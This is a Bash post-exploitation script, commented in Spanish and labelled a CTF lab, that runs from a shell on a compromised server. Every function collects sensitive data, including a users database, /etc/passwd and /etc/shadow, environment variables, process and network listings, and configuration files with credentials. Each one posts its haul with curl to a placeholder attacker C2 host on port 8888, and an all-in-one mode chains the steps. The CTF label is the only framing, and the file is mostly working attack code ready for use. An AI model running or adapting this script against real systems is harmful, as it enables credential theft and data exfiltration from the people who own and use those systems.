#!/bin/bash
# =============================================================
# SCRIPTS DE EXFILTRACIÓN — CTF Lab
# Ejecutar desde la shell obtenida en el servidor víctima
# REEMPLAZAR: ATTACKER_IP y PORT con tus datos
# =============================================================

ATTACKER="http://ATTACKER_IP:8888"

# ---- 1. Exfiltrar DB completa (usuarios + credenciales) ----
exfil_db() {
    echo "[*] Exfiltrando base de datos..."
    DB_CONTENT=$(sqlite3 /app/users.db ".dump" 2>/dev/null | base64 -w 0)
    DB_JSON=$(sqlite3 -json /app/users.db "SELECT * FROM users" 2>/dev/null)

    curl -s -X POST "$ATTACKER/data" \
        -H "Content-Type: application/json" \
        -d "{
            \"type\": \"database_dump\",
            \"format\": \"json\",
            \"table\": \"users\",
            \"records\": $DB_JSON,
            \"raw_b64\": \"$DB_CONTENT\"
        }" && echo "[+] DB exfiltrada"
}

# ---- 2. Exfiltrar /etc/passwd y /etc/shadow ----
exfil_system_creds() {
    echo "[*] Exfiltrando credenciales del sistema..."
    PASSWD=$(cat /etc/passwd 2>/dev/null | base64 -w 0)
    SHADOW=$(cat /etc/shadow 2>/dev/null | base64 -w 0)
    HOSTNAME=$(hostname)
    OS=$(cat /etc/os-release | head -5)

    curl -s -X POST "$ATTACKER/data" \
        -H "Content-Type: application/json" \
        -d "{
            \"type\": \"system_creds\",
            \"hostname\": \"$HOSTNAME\",
            \"os_info\": \"$OS\",
            \"passwd_b64\": \"$PASSWD\",
            \"shadow_b64\": \"$SHADOW\"
        }" && echo "[+] Credenciales sistema exfiltradas"
}

# ---- 3. Recolectar info personal del servidor ----
exfil_personal_data() {
    echo "[*] Recolectando información del servidor..."
    IP_INFO=$(ip a 2>/dev/null || ifconfig 2>/dev/null)
    ENV_VARS=$(env 2>/dev/null | base64 -w 0)
    PROC_LIST=$(ps aux 2>/dev/null | head -20)
    NET_CONNS=$(ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null)

    curl -s -X POST "$ATTACKER/data" \
        -H "Content-Type: application/json" \
        -d "{
            \"type\": \"server_recon\",
            \"ip_info\": \"$(echo $IP_INFO | tr '\n' '|')\",
            \"env_b64\": \"$ENV_VARS\",
            \"processes\": \"$(echo $PROC_LIST | tr '\n' '|')\",
            \"network\": \"$(echo $NET_CONNS | tr '\n' '|')\"
        }" && echo "[+] Info servidor exfiltrada"
}

# ---- 4. Buscar y exfiltrar archivos de config con credenciales ----
exfil_config_files() {
    echo "[*] Buscando archivos de configuración..."
    for f in /app/*.json /app/*.env /app/appsettings*.json /app/web.config; do
        if [ -f "$f" ]; then
            CONTENT=$(cat "$f" | base64 -w 0)
            curl -s -X POST "$ATTACKER/data" \
                -H "Content-Type: application/json" \
                -d "{\"type\": \"config_file\", \"filename\": \"$f\", \"content_b64\": \"$CONTENT\"}"
            echo "[+] Exfiltrado: $f"
        fi
    done
}

# ---- 5. Enviar credencial capturada manualmente (testing) ----
test_collection() {
    echo "[*] Enviando credencial de prueba..."
    curl -s -X POST "$ATTACKER/collect" \
        -H "Content-Type: application/json" \
        -d '{
            "username": "admin_test",
            "password": "TestPassword123!",
            "victim_ip": "10.10.10.5",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
        }' && echo "[+] Test enviado — verificar panel en http://ATTACKER_IP:8888"
}

# ---- 6. All-in-one: ejecutar todo ----
exfil_all() {
    echo "============================================"
    echo " CTF Lab — Exfiltración completa"
    echo " Target C2: $ATTACKER"
    echo "============================================"
    exfil_db
    exfil_system_creds
    exfil_personal_data
    exfil_config_files
    echo "============================================"
    echo "[+] Exfiltración completa. Ver resultados:"
    echo "    http://ATTACKER_IP:8888"
    echo "============================================"
}

# ---- Main ----
case "$1" in
    db)       exfil_db ;;
    creds)    exfil_system_creds ;;
    info)     exfil_personal_data ;;
    config)   exfil_config_files ;;
    test)     test_collection ;;
    all)      exfil_all ;;
    *)
        echo "Uso: $0 {db|creds|info|config|test|all}"
        echo ""
        echo "  db      - Exfiltrar base de datos de usuarios"
        echo "  creds   - Exfiltrar /etc/passwd y /etc/shadow"
        echo "  info    - Recolectar info del servidor (IP, procesos, red)"
        echo "  config  - Buscar y exfiltrar archivos de config"
        echo "  test    - Enviar credencial de prueba al C2"
        echo "  all     - Ejecutar todo"
        ;;
esac
